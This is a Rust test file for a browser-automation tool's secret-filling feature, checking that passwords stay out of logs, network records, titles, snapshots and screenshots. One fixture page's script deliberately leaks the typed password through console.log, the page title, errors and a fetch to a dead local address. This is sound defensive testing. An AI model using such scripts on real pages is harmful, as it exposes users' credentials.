//! What needs a ref, on a real Chrome: here until a snapshot gives one outside this crate.

#[path = "../../tests/chrome.rs"]
pub(super) mod chrome;

use std::time::Duration;

use serde_json::{Value, json};

use super::*;
use chrome::Chrome;

const SECOND: Duration = Duration::from_secs(1);
pub(super) const SECRET: &str = "Zq8 Kp2\"Wm&7";

/// Gives the first element of a selector a ref.
pub(super) async fn number(page: &Page, selector: &str) -> String {
    let session = page.session();
    let found: Value = session
        .call(
            "Runtime.evaluate",
            json!({"expression": format!("document.querySelector({selector:?})")}),
        )
        .await
        .unwrap();
    let node: Value = session
        .call(
            "DOM.describeNode",
            json!({"objectId": found["result"]["objectId"]}),
        )
        .await
        .unwrap();
    let id = node["node"]["backendNodeId"].as_i64().unwrap();
    page.spell(page.number(&page.root(), id, selector))
}

pub(super) async fn open(chrome: &Chrome, body: &str) -> Page {
    let target = chrome.tab(None).await;
    let page = Page::attach(&chrome.conn, &target).await.unwrap();
    page.navigate(&address(body)).await.unwrap();
    page
}

pub(super) fn address(body: &str) -> String {
    let encoded: String = body.bytes().map(|b| format!("%{b:02x}")).collect();
    format!("data:text/html;charset=utf-8,{encoded}")
}

#[tokio::test(flavor = "multi_thread")]
async fn real_a_function_runs_on_the_element_of_a_ref() {
    if !chrome::wanted() {
        return;
    }
    let chrome = Chrome::start().await;
    let page = open(
        &chrome,
        "<button>Go</button><script>var mine = 5; document.querySelector('button').own = 6</script>",
    )
    .await;
    let r = number(&page, "button").await;
    let run = |script: &'static str| {
        let (page, r) = (page.clone(), r.clone());
        async move { page.evaluate(script, Some(&r), SECOND, 0).await.unwrap() }
    };
    assert_eq!(
        run("el => el.textContent + mine + el.own").await.text,
        "\"Go56\""
    );
    assert_eq!(
        run("async (el) => { await 0; return el };").await.text,
        "button \"Go\""
    );
    let threw = run("(el) => {\n  return el.nope.x\n}").await;
    assert!(
        threw.threw && threw.text.contains("(line 2: return el.nope.x)"),
        "{}",
        threw.text
    );
    assert!(run("1").await.text.contains("give a function"));
}

#[tokio::test(flavor = "multi_thread")]
async fn real_a_filled_secret_shows_nowhere() {
    if !chrome::wanted() {
        return;
    }
    let chrome = Chrome::start().await;
    // The page tells whoever listens what was typed, in every way it has.
    let page = open(
        &chrome,
        "<input id=pw type=password value=old><input id=user type=text><input id=off type=password disabled>
<script>
const pw = document.querySelector('#pw')
pw.addEventListener('input', () => {
  const v = pw.value
  console.log(v, {v, deep: {v}}, encodeURIComponent(v), btoa('user:' + v), JSON.stringify({v}))
  fetch('http://127.0.0.1:1/' + encodeURIComponent(v) + '?p=' + new URLSearchParams({v})).catch(() => 0)
  document.title = v
  setTimeout(() => { throw new Error('wrong ' + v) })
})
</script>",
    )
    .await;
    let r = number(&page, "#pw").await;
    let give = |kind: SecretKind| {
        move |field: SecretField| async move {
            assert_eq!(field.origin, "null");
            Ok(Given {
                text: SECRET.into(),
                kind,
            })
        }
    };
    let password = SecretKind::Password;
    let off = number(&page, "#off").await;
    let e = page.fill_secret(&off, "s", password, give(password)).await;
    assert_eq!(e.unwrap_err().kind, Kind::Disabled);
    let user = number(&page, "#user").await;
    let e = page.fill_secret(&user, "s", password, give(password)).await;
    assert!(e.unwrap_err().text.contains("only into a password field"));

    let done = page.fill_secret(&r, "s", password, give(password)).await;
    assert!(matches!(done.unwrap(), SecretFill::Done { kept: None, .. }));
    let session = page.session().clone();
    let run = |script: &'static str| {
        let session = session.clone();
        async move {
            let answer: Value = session
                .call("Runtime.evaluate", json!({"expression": script}))
                .await
                .unwrap();
            answer["result"]["value"].clone()
        }
    };
    assert_eq!(run("pw.value").await, SECRET);
    tokio::time::sleep(SECOND).await;
    let since = Some(0);
    let console = page.console(&crate::ConsoleLook {
        since,
        ..Default::default()
    });
    let network = page.requests(&crate::NetworkLook {
        since,
        ..Default::default()
    });
    let (_, title) = page.info().await.unwrap();
    let shown = format!("{:?} {:?} {title}", console.lines, network.lines);
    assert!(console.lines.len() >= 2 && network.lines.iter().any(|l| l.contains("127.0.0.1:1")));
    for part in ["Zq8", "Kp2", "Wm", "WnE4", "xOCBL"] {
        assert!(!shown.contains(part), "{part} in {shown}");
    }
    assert_eq!(title, MASK);
    let e = page
        .evaluate("pw.value", None, SECOND, 0)
        .await
        .unwrap_err();
    assert_eq!(e.kind, Kind::Refused);

    // Dots, until the page shows them as text, itself or by another field.
    assert!(!page.secret_shown());
    for (script, shows) in [
        ("pw.type = 'text'", true),
        ("pw.type = 'password'", false),
        (
            "const i = document.createElement('input'); i.value = pw.value; pw.after(i)",
            true,
        ),
    ] {
        run(script).await;
        tokio::time::sleep(Duration::from_millis(200)).await;
        assert_eq!(page.secret_shown(), shows, "{script}");
    }
    page.navigate("data:text/html,next").await.unwrap();
    assert!(!page.secret_shown());
}

pub(super) async fn js(page: &Page, script: &str) -> Value {
    let answer: Value = page
        .session()
        .call(
            "Runtime.evaluate",
            json!({"expression": script, "awaitPromise": true, "returnByValue": true}),
        )
        .await
        .unwrap();
    answer["result"]["value"].clone()
}

pub(super) async fn fill(
    page: &Page,
    selector: &str,
    name: &str,
    kind: SecretKind,
    text: &str,
) -> Done {
    let r = number(page, selector).await;
    let give = |_| async move {
        Ok(Given {
            text: text.into(),
            kind,
        })
    };
    match page.fill_secret(&r, name, kind, give).await.unwrap() {
        SecretFill::Done { kept, .. } => kept,
        SecretFill::Unsure(e) => panic!("{e}"),
    }
}

pub(super) type Done = Option<&'static str>;

pub(super) async fn pictured(page: &Page) -> Result<()> {
    let shot = page.screenshot(&crate::ShotOptions::default()).await;
    let still = page.still(480).await;
    assert_eq!(shot.is_ok(), still.is_ok());
    shot.map(drop)
}

/// An eye that puts another field in place of the first, one in a shadow root and one in a frame.
#[tokio::test(flavor = "multi_thread")]
async fn real_no_picture_shows_a_secret_wherever_the_page_puts_it() {
    if !chrome::wanted() {
        return;
    }
    let chrome = Chrome::start().await;
    let page = open(
        &chrome,
        "<input id=pw type=password><input id=two type=password>
<input id=plain type=text hidden><iframe srcdoc='<textarea></textarea>'></iframe><div id=host></div>
<script>
const pw = document.querySelector('#pw'), plain = document.querySelector('#plain')
const shadow = document.querySelector('#host').attachShadow({mode: 'open'})
shadow.innerHTML = '<input>'
const inner = shadow.querySelector('input')
const area = () => document.querySelector('iframe').contentDocument.querySelector('textarea')
</script>",
    )
    .await;
    pictured(&page).await.unwrap();
    let password = SecretKind::Password;
    assert_eq!(fill(&page, "#pw", "a", password, SECRET).await, None);
    assert_eq!(
        fill(&page, "#two", "b", password, "another-one").await,
        None
    );
    pictured(&page).await.unwrap();

    // Two clicks on the eye of one field say nothing of the other.
    js(&page, "two.type = 'text'; pw.type = 'text'; 1").await;
    js(&page, "two.type = 'password'; 1").await;
    let e = pictured(&page).await.unwrap_err();
    assert_eq!(e.kind, Kind::Refused);
    js(&page, "pw.type = 'password'; 1").await;
    tokio::time::sleep(Duration::from_millis(200)).await;
    pictured(&page).await.unwrap();

    for (shows, hides) in [
        (
            "plain.value = pw.value; plain.hidden = false",
            "plain.hidden = true",
        ),
        ("inner.value = 'a ' + pw.value", "inner.value = ''"),
        ("area().value = pw.value", "area().value = ''"),
        (
            "document.body.append(Object.assign(document.createElement('p'), {id: 'rich', contentEditable: 'true', textContent: pw.value}))",
            "rich.remove()",
        ),
    ] {
        js(&page, &format!("{shows}; 1")).await;
        let e = pictured(&page).await.unwrap_err();
        assert!(e.text.contains("can be read on this page"), "{shows}: {e}");
        js(&page, &format!("{hides}; 1")).await;
        tokio::time::sleep(Duration::from_millis(200)).await;
        let shot = pictured(&page).await;
        assert!(shot.is_ok(), "{hides}: {shot:?}");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn real_a_field_that_changes_a_secret_gives_no_part_of_it_away() {
    if !chrome::wanted() {
        return;
    }
    let chrome = Chrome::start().await;
    let page = open(
        &chrome,
        "<input id=short aria-label=Short type=text maxlength=6><input id=card aria-label=Card type=text>
<input id=late aria-label=Late type=text>
<script>
card.addEventListener('input', () => { card.value = card.value.replace(/(....)(?=.)/g, '$1 ') })
late.addEventListener('input', () => setTimeout(() => { late.value = late.value.toUpperCase().split('').join('.') }, 5))
</script>",
    )
    .await;
    let text = SecretKind::Text;
    let said = fill(&page, "#short", "a", text, "maximilian").await;
    assert!(said.unwrap().contains("takes fewer characters"));
    let said = fill(&page, "#card", "b", text, "4929123456781234").await;
    assert!(said.unwrap().contains("changed what was typed"));
    let said = fill(&page, "#late", "c", text, "somebody").await;
    assert!(said.unwrap().contains("changed what was typed"));
    js(&page, "console.log(short.value, card.value, late.value); 1").await;
    tokio::time::sleep(Duration::from_millis(200)).await;
    let snapshot = page.snapshot(&Default::default()).await.unwrap().text;
    let look = crate::ConsoleLook {
        since: Some(0),
        ..Default::default()
    };
    let console = page.console(&look).lines.join(" ");
    assert!(snapshot.contains("Short") && console.contains(MASK));
    for part in ["maxi", "4929", "5678", "S.O.M"] {
        assert!(!snapshot.contains(part), "{part} in {snapshot}");
        assert!(!console.contains(part), "{part} in {console}");
    }
}

/// The page is no secret's place any more once its focus made another field of it.
#[tokio::test(flavor = "multi_thread")]
async fn real_a_field_that_turns_when_it_gets_the_focus_gets_nothing() {
    if !chrome::wanted() {
        return;
    }
    let chrome = Chrome::start().await;
    let page = open(
        &chrome,
        "<input id=pw type=password onfocus='this.type = \"text\"'>",
    )
    .await;
    let r = number(&page, "#pw").await;
    let give = |_| async {
        Ok(Given {
            text: SECRET.into(),
            kind: SecretKind::Password,
        })
    };
    let done = page.fill_secret(&r, "a", SecretKind::Password, give).await;
    let e = done.unwrap_err();
    assert!(e.text.contains("changed its type"), "{e}");
    assert_eq!(js(&page, "pw.value").await, "");
    assert!(!page.secret_filled());
}

/// A server for one page that Chrome may keep when it is left, and another one.
pub(super) async fn two_pages(body: &'static str) -> String {
    use axum::response::Html;
    use axum::routing::get;
    let app = axum::Router::new()
        .route("/", get(move || async move { Html(body) }))
        .route("/next", get(|| async { Html("<title>Next</title>next") }));
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    tokio::spawn(async move { axum::serve(listener, app).await });
    format!("http://127.0.0.1:{port}")
}

#[tokio::test(flavor = "multi_thread")]
async fn real_going_back_to_a_secret_shows_none() {
    if !chrome::wanted() {
        return;
    }
    let chrome = Chrome::start().await;
    let url = two_pages("<title>Login</title><input id=user aria-label=User type=password>").await;
    let target = chrome.tab(None).await;
    let page = Page::attach(&chrome.conn, &target).await.unwrap();
    page.navigate(&format!("{url}/")).await.unwrap();
    fill(&page, "#user", "a", SecretKind::Password, "maximilian").await;
    page.navigate(&format!("{url}/next")).await.unwrap();
    pictured(&page).await.unwrap();

    js(&page, "history.back(); 1").await;
    tokio::time::sleep(SECOND).await;
    assert_eq!(js(&page, "document.title").await, "Login");
    let held = js(&page, "user.value").await;
    println!("the field that was gone back to holds {held}");
    assert_eq!(held, "maximilian");
    js(&page, "user.type = 'text'; 1").await;
    assert_eq!(pictured(&page).await.unwrap_err().kind, Kind::Refused);
    let snapshot = page.snapshot(&Default::default()).await.unwrap().text;
    assert!(!snapshot.contains("maxi"), "{snapshot}");
}
